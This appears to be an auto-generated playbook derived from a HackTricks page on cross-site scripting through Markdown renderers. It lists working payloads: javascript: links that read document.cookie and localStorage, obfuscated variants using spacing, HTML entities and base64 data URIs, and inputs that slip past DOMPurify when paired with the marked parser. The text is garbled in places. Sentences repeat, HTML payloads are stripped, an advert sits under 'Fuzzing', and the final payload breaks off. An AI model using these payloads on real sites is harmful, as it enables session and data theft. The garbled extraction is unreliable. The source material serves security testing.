# XSS in Markdown

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-802116F253827B70`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/xss-cross-site-scripting/xss-in-markdown.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xss-cross-site-scripting/xss-in-markdown.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

The most common way to get XSS in markdown is to inject common HTML tags that execute javascript, because several makdown interpreters will also accept HTML You can find more examples in the main XSS page of hacktricks.

## Concept

The most common way to get XSS in markdown is to inject common HTML tags that execute javascript, because several makdown interpreters will also accept HTML You can find more examples in the main XSS page of hacktricks.

## Objective

Reproduce the documented solution for XSS in Markdown and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The most common way to get XSS in markdown is to inject common HTML tags that execute javascript, because several makdown interpreters will also accept HTML
- html
- alert(1)
- You can find more examples in the main XSS page of hacktricks.

## Phases

### analysis: HTML tags

The most common way to get XSS in markdown is to inject common HTML tags that execute javascript, because several makdown interpreters will also accept HTML You can find more examples in the main XSS page of hacktricks.

Documented artifact:

alert(1)

### analysis: Javascript links

If HTML tags aren't an option you could always try to play with markdown syntax:

**Expected:** [a](javascript:prompt(document.cookie))

[Basic](javascript:alert('Basic'))
[Local Storage](javascript:alert(JSON.stringify(localStorage)))
[CaseInsensitive](JaVaScRiPt:alert('CaseInsensitive'))
[URL](javascript://www.google.com%0Aalert('URL'))
[In Quotes]('javascript:alert("InQuotes")')
[a](j a v a s c r i p t:prompt(document.cookie))
[a](data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K)
[a](javascript:window.onerror=alert;throw%201)

### exploitation: HTML Sanitiser Markdown Bypass

The following code is sanitising HTML input and then passing it to the markdown parser, then, XSS can be triggered abusing miss-interpretations between Markdown and DOMPurify&#x20; Payloads example:

Documented artifact:

const qs = new URLSearchParams(location.search);
if (qs.get("content")?.length > 0) {
    document.body.innerHTML = marked.parse(DOMPurify.sanitize(qs.get("content")));
}

**Expected:** -----------------------------------------------
">yep
------------------------------------------------
[x](y '')">
----------------------------------------------
[](#'>)
----------------------------------------------
`">

### analysis: Fuzzing

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs Get the official PEASS & HackTricks swag Join the 💬 Discord group or the telegram group or follow me on Twitter 🐦@carlospolopm. Share

**Expected:** [a](javascript:prompt(document.cookie))
[a](j    a   v   a   s   c   r   i   p   t:prompt(document.cookie))
)\

\
[a](data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K)
[a](&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29)
\
[citelol]: (javascript:prompt(document.cookie))
[notmalicious](javascript:window.onerror=alert;throw%20document.cookie)
[test](javascript://%0d%0aprompt(1))
[test](javascript://%0d%0apromp

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/xss-cross-site-scripting/xss-in-markdown.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/xss-cross-site-scripting/xss-in-markdown.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
